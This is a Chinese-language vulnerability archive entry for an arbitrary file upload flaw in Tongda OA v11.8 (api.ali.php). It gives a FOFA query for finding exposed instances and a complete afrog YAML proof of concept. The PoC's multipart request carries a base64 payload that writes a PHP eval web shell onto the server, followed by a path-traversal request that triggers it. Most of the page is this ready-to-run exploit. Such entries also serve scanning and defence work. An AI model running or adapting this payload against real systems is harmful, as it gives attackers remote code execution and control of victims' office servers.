---
title: 'tongda-oa-api-ali-upload: 通达OA v11.8 api.ali.php任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA v11.8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-oa-api-ali-upload.yaml
biupoc_url: https://poc.biu.life/ti/AAI11awmB-rd7Q_Fovm5VxO4fPmWL6mU4-aA_X0kvRDUkptpQkaYm4iSHcwoqfHYUAdYRz6aQXYbzhl37U4VvBsQdvZ5jSKpv7UyzSC3orquN7v5GBaaobly-e5u2aPqGsAJdg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-api.ali.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16195551.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/tongda-oa-api-ali-upload.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.hackjie.com/docs/3313.html
- https://stack.chaitin.com/techblog/detail/212
---

# tongda-oa-api-ali-upload: 通达OA v11.8 api.ali.php任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AAI11awmB-rd7Q_Fovm5VxO4fPmWL6mU4-aA_X0kvRDUkptpQkaYm4iSHcwoqfHYUAdYRz6aQXYbzhl37U4VvBsQdvZ5jSKpv7UyzSC3orquN7v5GBaaobly-e5u2aPqGsAJdg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA v11.8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA（OfficeAnywhere网络智能办公系统）是由北京通达信科科技有限公司自主研发的协同办公自动化软件，是与中国企业管理实践相结合形成的综合管理办公平台。通达存在任意文件上传漏洞，攻击者可以通过指定接口上传任意文件，获取服务器管理权限。fofa-query: app="TDXK-通达OA"

## PoC

```yaml
id: tongda-oa-api-ali-upload

info:
  name: 通达OA v11.8 api.ali.php任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    通达OA（OfficeAnywhere网络智能办公系统）是由北京通达信科科技有限公司自主研发的协同办公自动化软件，是与中国企业管理实践相结合形成的综合管理办公平台。通达存在任意文件上传漏洞，攻击者可以通过指定接口上传任意文件，获取服务器管理权限。
    fofa-query: app="TDXK-通达OA"
  reference:
    - https://mp.weixin.qq.com/s/G6tSTQGl31xYgpMQnNx0dw
    

set:
  hosturl: request.url
  pathname: shortyear(0) + month(0)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /mobile/api/api.ali.php
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
         --WebKitFormBoundary{{rboundary}}\r\n\
         Content-Disposition: form-data; name=\"file\"; filename=\"fb6790f7.json\"\r\n\
         Content-Type: application/octet-stream\r\n\
         \r\n\
         {\"modular\":\"AllVariable\",\"a\":\"ZmlsZV9wdXRfY29udGVudHMoJy4uLy4uL2ZiNjc5MGY3LnBocCcsJzw/cGhwIGV2YWwoJF9QT1NUWyJwYXNzIl0pOycpOw==\",\"dataAnalysis\":\"{\"a\":\"錦',$BackData[dataAnalysis] => eval(base64_decode($BackData[a])));/*\"}\"}\r\n\
         --WebKitFormBoundary{{rboundary}}--"
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /inc/package/work.php?id=../../../../../myoa/attach/approve_center/{{pathname}}/%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E.fb6790f7
      headers:
          Cookie: PHPSESSID=8qabkksg1gs817uq8m5rlt2ja5; KEY_RANDOMDATA=18588
    expression: response.status == 200 && response.body.bcontains(b'+OK')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_tongda-oa-api-ali-upload-通达oa-v11-8-api-ali-php任意文件上传漏洞.yaml`](../../pocs/2025/2025_tongda-oa-api-ali-upload-通达oa-v11-8-api-ali-php任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-oa-api-ali-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-api.ali.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16195551.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/tongda-oa-api-ali-upload.yaml
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.hackjie.com/docs/3313.html
- https://stack.chaitin.com/techblog/detail/212
